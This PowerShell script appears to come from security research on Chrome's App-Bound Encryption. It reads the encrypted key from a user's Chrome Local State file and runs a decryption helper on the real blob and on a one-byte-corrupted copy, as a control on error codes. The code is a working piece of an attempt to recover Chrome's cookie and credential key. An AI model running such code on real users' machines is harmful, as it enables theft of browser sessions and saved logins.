# =====================================================================
# negative_control.ps1
#
# Runs the same IElevator::DecryptData call twice, from the same
# powershell.exe host, on two inputs:
#   Run 1 — the real APPB-stripped blob from Local State
#   Run 2 — the same blob with one byte flipped
#
# Purpose: test whether 0x8004A007 discriminates between a valid blob
# that fails path validation and an invalid blob that fails earlier.
# If Run 1 = 0x8004A007 and Run 2 = 0x8004A004 (or anything else),
# the HRESULT is informative. If Run 2 also = 0x8004A007, the HRESULT
# is not discriminating and the A1 result is weaker than reported.
# =====================================================================

$ErrorActionPreference = "Stop"

$localState = "C:\Users\faran\AppData\Local\Google\Chrome\User Data\Local State"
$scriptPath = Join-Path $PSScriptRoot "lolbas_decrypt.ps1"

# ---- Read the real APPB-stripped blob ----
$json = Get-Content $localState -Raw | ConvertFrom-Json
$appbB64 = $json.os_crypt.app_bound_encrypted_key
$raw = [Convert]::FromBase64String($appbB64)

$appbPrefix = [byte[]](0x41, 0x50, 0x50, 0x42)  # 'A','P','P','B'
for ($i = 0; $i -lt 4; $i++) {
    if ($raw[$i] -ne $appbPrefix[$i]) {
        throw "APPB prefix mismatch"
    }
}

$wrappedKey = $raw[4..($raw.Length - 1)]

# ---- Run 1: real blob ----
$validPath = Join-Path $env:TEMP "abe-valid.b64"
[IO.File]::WriteAllText($validPath, [Convert]::ToBase64String($wrappedKey))

Write-Host "===== RUN 1: valid blob ====="
$r1 = & $scriptPath -BlobPath $validPath
$r1 | ForEach-Object { Write-Host $_ }

# ---- Run 2: corrupted blob (flip byte 0 of the outer envelope) ----
$corrupted = [byte[]]$wrappedKey.Clone()
$corrupted[0] = $corrupted[0] -bxor 0xFF

$corruptPath = Join-Path $env:TEMP "abe-corrupted.b64"
[IO.File]::WriteAllText($corruptPath, [Convert]::ToBase64String($corrupted))

Write-Host ""
Write-Host "===== RUN 2: corrupted blob (byte 0 flipped) ====="
$r2 = & $scriptPath -BlobPath $corruptPath
$r2 | ForEach-Object { Write-Host $_ }

Remove-Item $validPath, $corruptPath -ErrorAction SilentlyContinue